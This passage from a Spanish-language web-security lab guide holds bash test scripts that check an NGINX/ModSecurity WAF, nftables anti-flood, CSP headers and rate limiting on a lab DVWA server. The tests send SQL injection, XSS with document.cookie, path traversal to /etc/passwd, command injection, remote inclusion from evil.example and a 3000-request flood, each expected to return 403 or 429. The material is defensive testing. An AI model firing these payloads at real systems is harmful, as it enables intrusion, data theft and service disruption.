# expect "descripción" "códigos_esperados_regex" curl-args...
expect(){
  local desc="$1" exp="$2"; shift 2
  local c; c=$(code "$@")
  if [[ $c =~ ^($exp)$ ]]; then ok "$desc → $c"; else ko "$desc → $c (esperado: $exp)"; fi
}

main() {
echo "A1-SegWeb · pruebas servidor · $(date) · objetivo: $S"

# ---------------------------------------------------------------------
sec "1. SERVICIOS"
for s in nginx php8.4-fpm mariadb nftables kea-dhcp4-server named; do
  if systemctl is-active --quiet "$s"; then ok "$s activo"; else ko "$s NO activo"; fi
done

# ---------------------------------------------------------------------
sec "2. NGINX + MODSECURITY"
if nginx -t >/dev/null 2>&1; then ok "nginx -t: sintaxis correcta"; else ko "nginx -t con errores"; nginx -t; fi

masters=$(pgrep -f "nginx: master process" | wc -l)
[[ $masters -eq 1 ]] && ok "Un único proceso master de NGINX" || ko "Hay $masters procesos master (debería ser 1)"

if [[ -f /etc/nginx/conf.d/modsecurity.conf ]]; then ok "conf.d/modsecurity.conf presente (WAF global)"; else ko "Falta conf.d/modsecurity.conf"; fi
if [[ -f /etc/nginx/conf.d/ratelimit.conf ]];   then ok "conf.d/ratelimit.conf presente";               else ko "Falta conf.d/ratelimit.conf (¿se quedó en .off?)"; fi

engine=$(grep -E '^SecRuleEngine' /etc/nginx/modsec/modsecurity.conf | awk '{print $2}')
[[ $engine == "On" ]] && ok "SecRuleEngine = On (modo bloqueo)" || ko "SecRuleEngine = $engine (debería ser On)"

rules=$(journalctl -u nginx -b --no-pager 2>/dev/null | grep -oE 'rules loaded inline/local/remote: [0-9]+/[0-9]+/[0-9]+' | tail -1)
nrules=$(echo "$rules" | awk -F'/' '{print $(NF-1)}')
if [[ -n $nrules && $nrules -gt 500 ]]; then ok "Reglas CRS cargadas: $nrules ($rules)"; else ko "No se ven reglas CRS cargadas ($rules)"; fi

info "Versión CRS: $(grep -m1 -oE 'OWASP_CRS/[0-9.a-z-]+' /var/log/nginx/error.log 2>/dev/null || echo 'aún sin alertas en error.log')"

# ---------------------------------------------------------------------
sec "3. NFTABLES"
if nft list set inet filter http_flood >/dev/null 2>&1; then ok "Set dinámico http_flood existe"; else ko "No existe el set http_flood"; fi
if nft list chain inet filter input | grep -q '@http_flood'; then ok "Regla anti-flood en la cadena input"; else ko "Falta la regla anti-flood"; fi
if nft list chain inet filter input | grep -q 'iifname "enp0s8" tcp dport { 80, 443 } ct state new accept'; then ok "HTTP/HTTPS abierto solo por enp0s8"; else ko "No se encuentra la regla accept 80/443 en enp0s8"; fi
pol=$(nft list chain inet filter input | grep -oE 'policy [a-z]+')
[[ $pol == "policy drop" ]] && ok "Cadena input con $pol" || ko "Cadena input con $pol"
if nft list table ip nat 2>/dev/null | grep -q masquerade; then ok "NAT masquerade intacto"; else ko "Falta el NAT masquerade"; fi
info "Contador anti-flood: $(nft list chain inet filter input | grep '@http_flood' | grep -oE 'packets [0-9]+ bytes [0-9]+')"

# ---------------------------------------------------------------------
sec "4. DNS DEL SERVIDOR"
okdns=0; for i in 1 2 3 4 5; do getent ahostsv4 github.com >/dev/null && okdns=$((okdns+1)); done
[[ $okdns -eq 5 ]] && ok "Resolución DNS 5/5" || ko "Resolución DNS $okdns/5"

# ---------------------------------------------------------------------
sec "5. WAF — PETICIONES LEGÍTIMAS"
sleep 2
expect "GET /login.php normal"                      "200"     "$S/login.php"
expect "GET / (redirige a login)"                   "200|302" "$S/"
expect "POST login legítimo (admin/password)"       "200|302" -X POST "$S/login.php" -d "username=admin&password=password&Login=Login"
expect "Búsqueda con texto normal"                  "200"     -G "$S/login.php" --data-urlencode "q=hola mundo 2026"

# ---------------------------------------------------------------------
sec "6. WAF — SQL INJECTION"
sleep 2
expect "SQLi GET tautología  id=1' OR '1'='1"       "403" -G "$S/login.php" --data-urlencode "id=1' OR '1'='1"
expect "SQLi GET UNION SELECT"                      "403" -G "$S/login.php" --data-urlencode "id=1 UNION SELECT user,password FROM users--"
expect "SQLi POST en el login"                      "403" -X POST "$S/login.php" --data-urlencode "username=admin' OR '1'='1' -- " --data-urlencode "password=x"
expect "SQLi time-based SLEEP(5)"                   "403" -G "$S/login.php" --data-urlencode "id=1' AND SLEEP(5)-- -"

# ---------------------------------------------------------------------
sec "7. WAF — XSS"
sleep 2
expect "XSS <script>alert(1)</script>"              "403" -G "$S/login.php" --data-urlencode "q=<script>alert(1)</script>"
expect "XSS <img onerror>"                          "403" -G "$S/login.php" --data-urlencode "q=<img src=x onerror=alert(document.cookie)>"
expect "XSS javascript: URI"                        "403" -G "$S/login.php" --data-urlencode "url=javascript:alert(1)"
expect "XSS en POST"                                "403" -X POST "$S/login.php" --data-urlencode "comment=<svg onload=alert(1)>"

# ---------------------------------------------------------------------
sec "8. WAF — LFI / RCE / PARÁMETROS SOSPECHOSOS"
sleep 2
expect "Path traversal ../../etc/passwd"            "403" -G "$S/login.php" --data-urlencode "file=../../../../etc/passwd"
expect "Path traversal codificado ..%2f"            "403" "$S/login.php?file=..%2f..%2f..%2fetc%2fpasswd"
expect "Inyección de comandos ;cat /etc/passwd"     "403" -G "$S/login.php" --data-urlencode "ip=127.0.0.1;cat /etc/passwd"
expect "Inyección de comandos \$(whoami)"           "403" -G "$S/login.php" --data-urlencode "ip=127.0.0.1 | whoami"
expect "Inclusión remota http://evil/shell.txt?"    "403" -G "$S/login.php" --data-urlencode "page=http://evil.example/shell.txt?"

# ---------------------------------------------------------------------
sec "9. WAF — ESCÁNERES Y RUTAS"
sleep 2
expect "User-Agent de escáner (Nikto)"              "403"     -A "Mozilla/5.00 (Nikto/2.6.1)" "$S/login.php"
expect "User-Agent de sqlmap"                       "403"     -A "sqlmap/1.8#stable (https://sqlmap.org)" "$S/login.php"
expect "Ruta admin inexistente (NO se detecta)"     "404"     "$S/admin/panel-inexistente"
info   "↑ Esperado: el CRS no considera ataque una ruta que no existe"

# ---------------------------------------------------------------------
sec "10. BACKUPS Y ARCHIVOS SENSIBLES"
sleep 2
expect "Backup /backup.sql"                         "403|404" "$S/backup.sql"
expect "Backup /config.php.bak"                     "403|404" "$S/config.php.bak"
expect "Backup /db.sql.gz"                          "403|404" "$S/db.sql.gz"
expect "Archivo /.env"                              "403|404" "$S/.env"
expect "Repositorio /.git/config"                   "403|404" "$S/.git/config"
expect "Repositorio /.git/HEAD"                     "403|404" "$S/.git/HEAD"
expect "/.gitignore"                                "403|404" "$S/.gitignore"
expect "/.dockerignore"                             "403|404" "$S/.dockerignore"
expect "/.htaccess"                                 "403|404" "$S/.htaccess"
expect "Config de DVWA /config/config.inc.php"      "200|403|404" "$S/config/config.inc.php"
c=$(curl -s --max-time 10 "$S/config/config.inc.php" | grep -c "p@ssw0rd")
[[ $c -eq 0 ]] && ok "config.inc.php no muestra la contraseña (PHP lo ejecuta, no lo sirve)" || ko "¡config.inc.php muestra la contraseña de la BD!"

# ---------------------------------------------------------------------
sec "11. CABECERAS DE SEGURIDAD (CSP y otras)"
sleep 1
H=$(curl -sI --max-time 10 "$S/login.php")
for h in "Content-Security-Policy" "X-Content-Type-Options: nosniff" "Referrer-Policy" "Permissions-Policy"; do
  echo "$H" | grep -qi "^$h" && ok "Cabecera $h" || ko "Falta cabecera $h"
done
csp=$(echo "$H" | grep -i '^Content-Security-Policy' | cut -d: -f2-)
for d in "script-src 'self'" "object-src 'none'" "frame-ancestors 'none'" "form-action 'self'"; do
  echo "$csp" | grep -q "$d" && ok "CSP incluye $d" || ko "CSP sin $d"
done
# La cabecera también debe ir en respuestas de error (directiva always)
H403=$(curl -sI --max-time 10 -G "$S/login.php" --data-urlencode "q=<script>alert(1)</script>")
echo "$H403" | grep -qi '^Content-Security-Policy' && ok "CSP presente también en la respuesta 403" || info "CSP no aparece en la 403 (la página la genera ModSecurity)"
# 5 peticiones seguidas → todas con CSP
n=0; for i in 1 2 3 4 5; do curl -sI --max-time 10 "$S/login.php" | grep -qi '^Content-Security-Policy' && n=$((n+1)); done
[[ $n -eq 5 ]] && ok "CSP en 5/5 respuestas" || ko "CSP solo en $n/5 respuestas"
expect "Página de prueba csp_test.html accesible"   "200" "$S/csp_test.html"

# ---------------------------------------------------------------------
sec "12. RATE-LIMIT (NGINX limit_req)"
info "Esperando 3 s para vaciar el cubo de peticiones…"
sleep 3
declare -A R=()
for i in $(seq 1 60); do c=$(code "$S/login.php"); R[$c]=$(( ${R[$c]:-0} + 1 )); done
for c in "${!R[@]}"; do info "Código $c: ${R[$c]} respuestas"; done
[[ ${R[429]:-0} -gt 0 ]] && ok "Rate-limit activo: ${R[429]} respuestas 429 de 60" || ko "Ninguna respuesta 429 (rate-limit no actúa)"
[[ ${R[200]:-0} -gt 0 ]] && ok "Las primeras peticiones pasan: ${R[200]} respuestas 200" || ko "Ninguna petición pasó"
sleep 3
expect "Tras 3 s de pausa, vuelve a responder"      "200" "$S/login.php"

# ---------------------------------------------------------------------
sec "13. LOGS / EVIDENCIAS"
info "Bloqueos totales del WAF en error.log: $(grep -c 'Access denied' /var/log/nginx/error.log)"
info "Peticiones limitadas en error.log:     $(grep -c 'limiting requests' /var/log/nginx/error.log)"
echo "  Top reglas disparadas (audit log):"
grep -oE '\[id "[0-9]+"\]' /var/log/nginx/modsec_audit.log 2>/dev/null | sort | uniq -c | sort -rn | head -15 | sed 's/^/     /'
echo "  Últimos 3 bloqueos:"
grep 'Access denied' /var/log/nginx/error.log | tail -3 | grep -oE '\[id "[0-9]+"\]|\[msg "[^"]+"\]|request: "[^"]+"' | paste - - - | sed 's/^/     /'

# ---------------------------------------------------------------------
sec "RESUMEN"
printf "  \e[32mOK: %d\e[0m   \e[31mFALLOS: %d\e[0m\n" "$PASS" "$FAIL"
echo "  Salida guardada en: $OUT"
}

main 2>&1 | tee "$OUT"
chown "$USR":"$USR" "$OUT" 2>/dev/null
```

### 13.6 Código completo: `test_cliente.sh`

```bash
#!/usr/bin/env bash
# =====================================================================
#  A1-SegWeb — Batería de pruebas desde un CLIENTE de la LAN
#  (VM en 192.168.6.0/24 que recibe IP por Kea)
#  Uso:   bash test_cliente.sh [URL]
#  Por defecto URL = http://192.168.6.123
#  Requiere: curl, apache2-utils (ab)  →  sudo apt install curl apache2-utils
# =====================================================================

S="${1:-http://192.168.6.123}"
SRV=$(echo "$S" | sed -E 's#https?://([^/:]+).*#\1#')
mkdir -p ~/evidencias
OUT=~/evidencias/test_cliente_$(date +%F_%H%M).txt
PASS=0; FAIL=0

ok()  { printf "  \e[32m[OK]\e[0m    %s\n" "$1"; PASS=$((PASS+1)); }
ko()  { printf "  \e[31m[FALLO]\e[0m %s\n" "$1"; FAIL=$((FAIL+1)); }
info(){ printf "  \e[33m[INFO]\e[0m  %s\n" "$1"; }
sec() { printf "\n\e[1;34m==================== %s ====================\e[0m\n" "$1"; }
code(){ curl -s -o /dev/null --max-time 10 -w '%{http_code}' "$@"; }
expect(){
  local desc="$1" exp="$2"; shift 2
  local c; c=$(code "$@")
  if [[ $c =~ ^($exp)$ ]]; then ok "$desc → $c"; else ko "$desc → $c (esperado: $exp)"; fi
}

main() {
echo "A1-SegWeb · pruebas cliente · $(date) · objetivo: $S"

# ---------------------------------------------------------------------
sec "1. RED DEL CLIENTE (Kea DHCP)"
ipcli=$(ip -4 -br a | grep -oE '192\.168\.6\.[0-9]+' | head -1)
[[ -n $ipcli ]] && ok "IP del cliente en la LAN: $ipcli" || ko "El cliente no tiene IP en 192.168.6.0/24"
gw=$(ip route | awk '/default/ {print $3; exit}')
[[ $gw == "$SRV" ]] && ok "Puerta de enlace = maestro ($gw)" || info "Puerta de enlace: $gw"
ping -c1 -W2 "$SRV" >/dev/null && ok "Ping al maestro" || ko "Sin ping al maestro"
command -v ab >/dev/null && ok "ab (apache2-utils) instalado" || ko "Falta ab: sudo apt install apache2-utils"

# ---------------------------------------------------------------------
sec "2. ACCESO WEB"
expect "GET /login.php"                             "200"     "$S/login.php"
curl -sI --max-time 10 "$S/login.php" | head -1 | sed 's/^/  /'

# ---------------------------------------------------------------------
sec "3. WAF — LAS 5 PRUEBAS DEL ENUNCIADO (+ backup)"
sleep 2
expect "1 Petición normal"                          "200" -H "X-Prueba: 1" "$S/login.php"
expect "2 SQL Injection"                            "403" -H "X-Prueba: 2" -G "$S/login.php" --data-urlencode "id=1' OR '1'='1"
expect "3 XSS"                                      "403" -H "X-Prueba: 3" -G "$S/login.php" --data-urlencode "q=<script>alert(1)</script>"
expect "4 Ruta admin inexistente (no detectada)"    "404" -H "X-Prueba: 4" "$S/admin/panel-inexistente"
expect "5 Parámetro sospechoso ../etc/passwd"       "403" -H "X-Prueba: 5" -G "$S/login.php" --data-urlencode "file=../../../../etc/passwd"
expect "6 Backup /backup.sql"                       "403|404" -H "X-Prueba: 6" "$S/backup.sql"

# ---------------------------------------------------------------------
sec "4. WAF — ATAQUES ADICIONALES"
sleep 2
expect "SQLi UNION SELECT"                          "403" -G "$S/login.php" --data-urlencode "id=1 UNION SELECT user,password FROM users--"
expect "SQLi en POST (login)"                       "403" -X POST "$S/login.php" --data-urlencode "username=admin' OR '1'='1' -- " --data-urlencode "password=x"
expect "XSS <img onerror>"                          "403" -G "$S/login.php" --data-urlencode "q=<img src=x onerror=alert(1)>"
expect "Inyección de comandos"                      "403" -G "$S/login.php" --data-urlencode "ip=127.0.0.1;cat /etc/passwd"
expect "User-Agent Nikto"                           "403" -A "Mozilla/5.00 (Nikto/2.6.1)" "$S/login.php"
sleep 2
expect "/.git/config"                               "403|404" "$S/.git/config"
expect "/.env"                                      "403|404" "$S/.env"

# ---------------------------------------------------------------------
sec "5. CABECERAS"
H=$(curl -sI --max-time 10 "$S/login.php")
for h in "Content-Security-Policy" "X-Content-Type-Options" "Referrer-Policy" "Permissions-Policy"; do
  echo "$H" | grep -qi "^$h" && ok "Cabecera $h" || ko "Falta $h"
done
echo "$H" | grep -i '^Content-Security-Policy' | sed 's/^/  /'

# ---------------------------------------------------------------------
sec "6. RATE-LIMIT NGINX (L7) desde la LAN"
sleep 3
declare -A R=()
for i in $(seq 1 60); do c=$(code "$S/login.php"); R[$c]=$(( ${R[$c]:-0} + 1 )); done
for c in "${!R[@]}"; do info "Código $c: ${R[$c]}"; done
[[ ${R[429]:-0} -gt 0 ]] && ok "Rate-limit activo (${R[429]}×429)" || ko "Sin respuestas 429"

# ---------------------------------------------------------------------
sec "7. ANTI-FLOOD NFTABLES (L4) con ab"
if command -v ab >/dev/null; then
  sleep 3
  info "Lanzando 3000 peticiones, 100 concurrentes, SIN keep-alive (cada petición = conexión nueva)…"
  ab -r -s 5 -n 3000 -c 100 "$S/login.php" > /tmp/ab_flood.txt 2>&1
  grep -E "Complete requests|Failed requests|Non-2xx responses|Requests per second|Time taken" /tmp/ab_flood.txt | sed 's/^/  /'
  cp /tmp/ab_flood.txt ~/evidencias/ab_flood_$(date +%H%M).txt
  non2xx=$(grep -oE 'Non-2xx responses: +[0-9]+' /tmp/ab_flood.txt | grep -oE '[0-9]+$')
  [[ ${non2xx:-0} -gt 0 ]] && ok "El servidor rechazó $non2xx peticiones (429 de NGINX)" || info "Sin respuestas no-2xx"
  info "Si 'Time taken' es alto o hay 'Failed requests', nftables está descartando SYN (retransmisiones)"
  info ">>> AHORA, en el maestro, ejecuta:"
  echo "        sudo nft list set inet filter http_flood"
  echo "        sudo nft list chain inet filter input | grep http_flood"
  info "    Debe aparecer la IP $ipcli en el set y el contador 'packets' > 0"
  sleep 3
  expect "Pasado el flood, el cliente vuelve a tener acceso" "200" "$S/login.php"
else
  ko "No se puede probar: instala apache2-utils"
fi

# ---------------------------------------------------------------------
sec "8. PRUEBAS MANUALES EN EL NAVEGADOR"
cat <<EOF
  [ ] $S/csp_test.html  + F12 → Consola
        Debe salir: "Refused to execute inline script…" y
                    "Refused to load the script 'https://cdn.jsdelivr.net/…'"
        El texto del párrafo NO cambia.
  [ ] F12 → Red → login.php → Cabeceras de respuesta: Content-Security-Policy
  [ ] $S/login.php?id=1' OR '1'='1      → página 403 Forbidden
  [ ] $S/login.php?q=<script>alert(1)</script>  → 403 Forbidden
  [ ] $S/.git/config                     → 404
  [ ] Pulsar F5 muy rápido muchas veces   → 429 Too Many Requests
  [ ] DVWA: login admin/password → "XSS (Reflected)" → escribir <script>alert(1)</script>
        → 403 (el WAF lo para antes de que llegue a PHP)
EOF

# ---------------------------------------------------------------------
sec "RESUMEN"
printf "  \e[32mOK: %d\e[0m   \e[31mFALLOS: %d\e[0m\n" "$PASS" "$FAIL"
echo "  Salida guardada en: $OUT"
}

main 2>&1 | tee "$OUT"
```
